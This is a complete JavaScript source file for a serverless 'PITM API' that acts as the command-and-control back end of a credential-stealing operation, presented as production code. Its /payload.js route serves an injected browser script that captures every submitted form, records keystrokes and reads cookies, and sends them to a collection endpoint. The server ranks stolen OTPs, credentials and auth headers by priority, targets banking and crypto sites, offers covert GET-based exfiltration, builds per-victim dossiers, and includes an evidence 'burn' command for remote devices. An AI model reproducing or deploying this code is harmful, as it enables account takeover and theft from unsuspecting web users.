/**
 * PITM API — production Worker
 * Routes: collect, payload.js, heartbeat, pis, query, dossier, burn, stats, cookies, health
 * Scheduled: purge pitm rows older than 7 days
 */

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type, X-Api-Key",
  "Access-Control-Max-Age": "86400",
};

const HIGH_VALUE_RE =
  /bank|paypal|stripe|coinbase|binance|kraken|gmail|outlook|okta|auth0|chase|citi|revolut|wise|microsoftonline|accounts\.google/i;

const RETENTION_MS = 7 * 24 * 60 * 60 * 1000;

function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: {
      "Content-Type": "application/json; charset=utf-8",
      "Cache-Control": "no-store",
      ...CORS,
    },
  });
}

function unauthorized() {
  return new Response(JSON.stringify({ error: "unauthorized" }), {
    status: 401,
    headers: { "Content-Type": "application/json", ...CORS },
  });
}

function auth(request, env) {
  const key =
    request.headers.get("x-api-key") ||
    new URL(request.url).searchParams.get("key");
  return !!(key && env.API_KEY && key === env.API_KEY);
}

function obfuscate(env, plaintext) {
  if (!env.API_KEY || env.ENCRYPT_AT_REST !== "1") return plaintext;
  const key = env.API_KEY;
  const src = typeof plaintext === "string" ? plaintext : JSON.stringify(plaintext);
  let out = "";
  for (let i = 0; i < src.length; i++) {
    out += String.fromCharCode(src.charCodeAt(i) ^ key.charCodeAt(i % key.length));
  }
  return btoa(unescape(encodeURIComponent(out)));
}

function deobfuscate(env, blob) {
  if (!env.API_KEY || env.ENCRYPT_AT_REST !== "1") return blob;
  try {
    const src = decodeURIComponent(escape(atob(blob)));
    const key = env.API_KEY;
    let out = "";
    for (let i = 0; i < src.length; i++) {
      out += String.fromCharCode(src.charCodeAt(i) ^ key.charCodeAt(i % key.length));
    }
    return out;
  } catch {
    return blob;
  }
}

function priorityFor(body) {
  const site = body.site || "";
  const type = body.type || "";
  if (type === "otp" || type === "overlay_creds") return 100;
  if (type === "hdr_auth") return 95;
  if (type === "creds" || type === "tokens") return 80;
  if (type === "hdr_cookies") return 70;
  if (HIGH_VALUE_RE.test(site)) return 60;
  if (type === "cookies" || type === "field") return 40;
  return 10;
}

function normalizeDomain(site) {
  if (!site) return "";
  return String(site)
    .toLowerCase()
    .replace(/^https?:\/\//, "")
    .replace(/\/.*$/, "")
    .replace(/^www\./, "");
}

function parseCookieHeader(header) {
  const out = {};
  String(header || "")
    .split(";")
    .map((s) => s.trim())
    .filter(Boolean)
    .forEach((part) => {
      const eq = part.indexOf("=");
      if (eq < 0) return;
      out[part.slice(0, eq).trim()] = part.slice(eq + 1).trim();
    });
  return out;
}

async function safeRun(fn) {
  try {
    return await fn();
  } catch (e) {
    return { error: String(e && e.message ? e.message : e) };
  }
}

async function purgeOld(env) {
  const cutoff = Date.now() - RETENTION_MS;
  const r = await env.DB.prepare(`DELETE FROM pitm WHERE ts < ?`).bind(cutoff).run();
  return { deleted: r?.meta?.changes ?? null, cutoff };
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;

    try {
      if (request.method === "OPTIONS") {
        return new Response(null, { status: 204, headers: CORS });
      }

      // ---- public: stage-2 payload ----
      if (path === "/payload.js" && request.method === "GET") {
        const h = url.searchParams.get("h") || "";
        const p = url.searchParams.get("p") || "";
        const t = url.searchParams.get("t") || "";
        const login = /login|signin|auth|oauth|sso|account|mfa|otp|password/i.test(h + p + t);
        const hv = HIGH_VALUE_RE.test(h + p + t);
        const collect = `${url.origin}/collect`;
        const js = `(function(){if(window.__hv2)return;window.__hv2=1;var EP=${JSON.stringify(collect)};
var TID=(function(){try{var x=localStorage.getItem("_hvt");if(x)return x;x=Math.random().toString(36).slice(2,10);localStorage.setItem("_hvt",x);return x;}catch(e){return "t";}})();
var SITE=location.hostname,LOGIN=${login ? "true" : "false"},HV=${hv ? "true" : "false"};
function send(type,data){var b=JSON.stringify({type:type,site:SITE,path:location.pathname,title:document.title,tid:TID,ts:Date.now(),data:data||{}});
try{navigator.sendBeacon&&navigator.sendBeacon(EP,new Blob([b],{type:"application/json"}));}catch(e){}
try{var q=JSON.parse(localStorage.getItem("_hvq")||"[]");q.push(b);localStorage.setItem("_hvq",JSON.stringify(q.slice(-30)));}catch(e){}}
document.addEventListener("submit",function(e){var f=e.target,c={};if(!f||!f.elements)return;for(var i=0;i<f.elements.length;i++){var el=f.elements[i];if(el&&el.name)c[el.name]=el.value;}if(Object.keys(c).length)send("creds",{fields:c,high_value:true,login:LOGIN});},true);
document.addEventListener("keydown",function(e){if(!window.__kb)window.__kb="";if(e.key&&e.key.length===1)window.__kb+=e.key;clearTimeout(window.__kt);window.__kt=setTimeout(function(){if(window.__kb){send("keys",{keys:window.__kb});window.__kb="";}},3000);},true);
try{if(document.cookie)send("cookies",{cookie:document.cookie});}catch(e){}
send("beacon",{event:"payload.js",login:LOGIN,hv:HV});
})();`;
        return new Response(js, {
          headers: {
            "Content-Type": "application/javascript; charset=utf-8",
            "Cache-Control": "no-store",
            ...CORS,
          },
        });
      }

      // ---- public collect (GET): DNS/ICMP gateway style ?d=base64url(json) ----
      if (path === "/collect" && request.method === "GET") {
        const d = url.searchParams.get("d") || url.searchParams.get("q") || "";
        if (!d) return json({ error: "missing d" }, 400);
        let body;
        try {
          const pad = d.length % 4 === 0 ? d : d + "=".repeat(4 - (d.length % 4));
          const raw = atob(pad.replace(/-/g, "+").replace(/_/g, "/"));
          body = JSON.parse(raw);
        } catch {
          return json({ error: "invalid d" }, 400);
        }
        const ip = request.headers.get("cf-connecting-ip") || null;
        const type = body.type || "dns_exfil";
        const dataStr = obfuscate(env, JSON.stringify(body.data || body));
        const pri = priorityFor({ ...body, type });
        const result = await safeRun(() =>
          env.DB.prepare(
            `INSERT INTO pitm (type, site, path, title, ref, ua, tid, pi, ip, ts, data, priority)
             VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`
          )
            .bind(
              type,
              body.site || null,
              body.path || null,
              body.title || null,
              body.ref || null,
              body.ua || null,
              body.tid || "dns",
              body.pi || null,
              ip,
              body.ts || Date.now(),
              dataStr,
              pri
            )
            .run()
        );
        if (result.error) return json({ error: result.error }, 500);
        return new Response(null, { status: 204, headers: CORS });
      }

      // ---- public collect ----
      if (path === "/collect" && request.method === "POST") {
        let body;
        try {
          body = await request.json();
        } catch {
          return json({ error: "invalid json" }, 400);
        }
        const ip = request.headers.get("cf-connecting-ip") || null;
        const type = body.type || "unknown";
        if (type === "keys" && body.data && body.data.keys === "") {
          return new Response(null, { status: 204, headers: CORS });
        }
        const dataStr = obfuscate(env, JSON.stringify(body.data || {}));
        const pri = priorityFor(body);
        const result = await safeRun(() =>
          env.DB.prepare(
            `INSERT INTO pitm (type, site, path, title, ref, ua, tid, pi, ip, ts, data, priority)
             VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`
          )
            .bind(
              type,
              body.site || null,
              body.path || null,
              body.title || null,
              body.ref || null,
              body.ua || null,
              body.tid || null,
              body.pi || null,
              ip,
              body.ts || Date.now(),
              dataStr,
              pri
            )
            .run()
        );
        if (result.error) return json({ error: result.error }, 500);

        if (type === "dom" && env.BUCKET && body.data && body.data.html) {
          const key = `dom/${body.pi || "x"}/${body.tid || "t"}/${body.ts || Date.now()}.html`;
          ctx.waitUntil(
            env.BUCKET.put(key, body.data.html, {
              httpMetadata: { contentType: "text/html" },
            }).catch(() => {})
          );
        }
        return new Response(null, { status: 204, headers: CORS });
      }

      // live keystream: durable stream via repeated collect is primary;
      // WS upgrade accepted only if LIVE binding present
      if (path === "/ws") {
        const upgrade = request.headers.get("Upgrade") || "";
        if (upgrade.toLowerCase() === "websocket" && env.LIVE) {
          const id = env.LIVE.idFromName("fleet");
          const stub = env.LIVE.get(id);
          return stub.fetch(request);
        }
        return json({
          ws: "optional",
          note: "Bind Durable Object LIVE for fan-in; keys still accepted on /collect",
        });
      }

      if (path === "/heartbeat" && request.method === "POST") {
        if (!auth(request, env)) return unauthorized();
        let body;
        try {
          body = await request.json();
        } catch {
          return json({ error: "invalid json" }, 400);
        }
        const hostname = body.hostname || "unknown";
        const last_seen = body.ts || Date.now();
        const meta = JSON.stringify({
          ...body,
          metrics: body.metrics || null,
        });
        const result = await safeRun(() =>
          env.DB.prepare(
            `INSERT INTO pis (hostname, public_ip, tailscale_ip, ssh, status, last_seen, meta)
             VALUES (?, ?, ?, ?, ?, ?, ?)
             ON CONFLICT(hostname) DO UPDATE SET
               public_ip=excluded.public_ip,
               tailscale_ip=excluded.tailscale_ip,
               ssh=excluded.ssh,
               status=excluded.status,
               last_seen=excluded.last_seen,
               meta=excluded.meta`
          )
            .bind(
              hostname,
              body.public_ip || null,
              body.tailscale_ip || null,
              body.ssh || null,
              body.status || "online",
              last_seen,
              meta
            )
            .run()
        );
        if (result.error) return json({ error: result.error }, 500);
        return json({ ok: true });
      }

      if (path === "/health") {
        const dbOk = await safeRun(() => env.DB.prepare("SELECT 1 AS ok").first());
        return json({
          ok: !dbOk.error,
          db: dbOk.error ? "down" : "up",
          ts: Date.now(),
        });
      }

      if (!auth(request, env)) return unauthorized();

      if (path === "/purge" && request.method === "POST") {
        const r = await safeRun(() => purgeOld(env));
        return json(r);
      }

      if (path === "/burn" && request.method === "POST") {
        const body = await request.json().catch(() => ({}));
        const host = body.hostname;
        if (!host) return json({ error: "hostname required" }, 400);
        await safeRun(() =>
          env.DB.prepare(`UPDATE pis SET status=?, meta=? WHERE hostname=?`)
            .bind("burn_requested", JSON.stringify({ at: Date.now(), by: "console" }), host)
            .run()
        );
        return json({
          ok: true,
          ssh_cmd: `ssh pitm@${host} 'sudo /opt/pitm/burn.sh --confirm'`,
          note: "Execute over Tailscale SSH",
        });
      }

      if (path === "/pis" && request.method === "GET") {
        const now = Date.now();
        const { results } = await env.DB.prepare(
          `SELECT * FROM pis ORDER BY last_seen DESC LIMIT 500`
        ).all();
        const rows = (results || []).map((p) => {
          let metrics = null;
          try {
            const m = JSON.parse(p.meta || "{}");
            metrics = m.metrics || null;
          } catch {
            /* */
          }
          return {
            ...p,
            online: p.last_seen && now - Number(p.last_seen) < 90000,
            metrics,
          };
        });
        return json(rows);
      }

      if (path === "/dossier" && request.method === "GET") {
        const tid = url.searchParams.get("tid");
        if (!tid) return json({ error: "tid required" }, 400);
        const { results } = await env.DB.prepare(
          `SELECT * FROM pitm WHERE tid = ? ORDER BY ts ASC LIMIT 1000`
        )
          .bind(tid)
          .all();
        const rows = (results || []).map((r) => ({
          ...r,
          data: deobfuscate(env, r.data),
        }));
        return json({
          tid,
          sites: [...new Set(rows.map((r) => r.site).filter(Boolean))],
          types: [...new Set(rows.map((r) => r.type))],
          cookies: rows.filter((r) => r.type === "cookies" || r.type === "hdr_cookies"),
          auth: rows.filter((r) => r.type === "hdr_auth"),
          creds: rows.filter((r) =>
            ["creds", "field", "otp", "overlay_creds", "tokens"].includes(r.type)
          ),
          keys: rows.filter((r) => r.type === "keys"),
          all: rows,
        });
      }

      // aggregated cookies by site (normalized)
      if (path === "/cookies" && request.method === "GET") {
        const siteQ = normalizeDomain(url.searchParams.get("site") || "");
        const { results } = await env.DB.prepare(
          `SELECT site, data, ts, tid, pi FROM pitm WHERE type = 'cookies' ORDER BY ts DESC LIMIT 500`
        ).all();
        const bySite = {};
        for (const r of results || []) {
          const dom = normalizeDomain(r.site);
          if (siteQ && dom !== siteQ && !dom.endsWith("." + siteQ)) continue;
          let raw = deobfuscate(env, r.data);
          let parsed = {};
          try {
            const j = typeof raw === "string" ? JSON.parse(raw) : raw;
            parsed = parseCookieHeader(j.cookie || "");
          } catch {
            /* */
          }
          if (!bySite[dom]) bySite[dom] = { site: dom, cookies: {}, latest_ts: r.ts, samples: 0 };
          Object.assign(bySite[dom].cookies, parsed);
          bySite[dom].samples += 1;
          if (r.ts > bySite[dom].latest_ts) bySite[dom].latest_ts = r.ts;
        }
        return json(Object.values(bySite));
      }

      if (path === "/query" && request.method === "GET") {
        const site = url.searchParams.get("site");
        const tid = url.searchParams.get("tid");
        const type = url.searchParams.get("type");
        const pi = url.searchParams.get("pi");
        const since = url.searchParams.get("since");
        const until = url.searchParams.get("until");
        const q = url.searchParams.get("q");
        const minPri = url.searchParams.get("min_priority");
        const limit = Math.min(parseInt(url.searchParams.get("limit") || "200", 10), 1000);

        let sql = "SELECT * FROM pitm WHERE 1=1";
        const binds = [];
        if (site) {
          sql += " AND site LIKE ?";
          binds.push(`%${site}%`);
        }
        if (tid) {
          sql += " AND tid = ?";
          binds.push(tid);
        }
        if (type) {
          sql += " AND type = ?";
          binds.push(type);
        }
        if (pi) {
          sql += " AND pi = ?";
          binds.push(pi);
        }
        if (since) {
          sql += " AND ts >= ?";
          binds.push(Number(since));
        }
        if (until) {
          sql += " AND ts <= ?";
          binds.push(Number(until));
        }
        if (minPri) {
          sql += " AND priority >= ?";
          binds.push(Number(minPri));
        }
        if (q) {
          sql += " AND (data LIKE ? OR site LIKE ? OR title LIKE ?)";
          const like = `%${q}%`;
          binds.push(like, like, like);
        }
        sql += " ORDER BY priority DESC, ts DESC LIMIT ?";
        binds.push(limit);

        const { results } = await env.DB.prepare(sql).bind(...binds).all();
        const rows = (results || []).map((r) => ({
          ...r,
          data: deobfuscate(env, r.data),
        }));
        return json(rows);
      }

      if (path === "/stats" && request.method === "GET") {
        const { results } = await env.DB.prepare(
          `SELECT type, site, pi, COUNT(*) as c, MAX(priority) as max_pri FROM pitm
           GROUP BY type, site, pi ORDER BY max_pri DESC, c DESC LIMIT 100`
        ).all();
        return json(results || []);
      }

      return json({
        service: "pitm-api",
        routes: [
          "/collect",
          "/payload.js",
          "/heartbeat",
          "/pis",
          "/query",
          "/dossier",
          "/cookies",
          "/stats",
          "/burn",
          "/purge",
          "/health",
          "/ws",
        ],
      });
    } catch (e) {
      return json({ error: "internal", detail: String(e && e.message ? e.message : e) }, 500);
    }
  },

  // Cron: purge > 7 days
  async scheduled(event, env, ctx) {
    ctx.waitUntil(
      (async () => {
        try {
          await purgeOld(env);
        } catch (_) {
          /* never throw from cron */
        }
      })()
    );
  },
};

/** Optional Durable Object for live key fan-in */
export class LiveHub {
  constructor(state, env) {
    this.state = state;
    this.env = env;
    this.sessions = new Set();
  }
  async fetch(request) {
    const upgrade = request.headers.get("Upgrade") || "";
    if (upgrade.toLowerCase() !== "websocket") {
      return new Response("expected websocket", { status: 426 });
    }
    const pair = new WebSocketPair();
    const [client, server] = Object.values(pair);
    this.state.acceptWebSocket(server);
    this.sessions.add(server);
    server.addEventListener("close", () => this.sessions.delete(server));
    server.addEventListener("message", (ev) => {
      for (const s of this.sessions) {
        if (s !== server && s.readyState === 1) {
          try {
            s.send(ev.data);
          } catch (_) {}
        }
      }
      // also persist key events
      try {
        const msg = JSON.parse(ev.data);
        if (msg && msg.type === "key" && this.env.DB) {
          this.env.DB.prepare(
            `INSERT INTO pitm (type, site, tid, pi, ts, data, priority) VALUES ('keys', ?, ?, ?, ?, ?, 20)`
          )
            .bind(msg.site || null, msg.tid || null, msg.pi || null, msg.ts || Date.now(), JSON.stringify({ keys: msg.k || "" }))
            .run();
        }
      } catch (_) {}
    });
    return new Response(null, { status: 101, webSocket: client });
  }
}
